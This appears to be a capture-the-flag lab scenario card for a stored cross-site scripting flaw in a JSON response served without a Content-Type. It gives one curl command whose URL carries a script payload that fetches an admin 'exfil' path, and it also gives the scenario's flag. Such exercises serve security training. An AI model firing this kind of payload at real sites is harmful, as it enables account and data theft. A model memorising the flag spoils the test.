# Scenario 027 — Stored XSS in JSON response rendered without Content-Type

**Port:** 8027 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** XSS-JSON

```
curl -d 'url=http://127.0.0.1:80/api/note?n=<script>fetch("/admin/exfil")</script>' http://localhost:8027/report
```

## Flag
`FLAG{cdbdce8a350f3398f1b8f07aea8dc07e}`
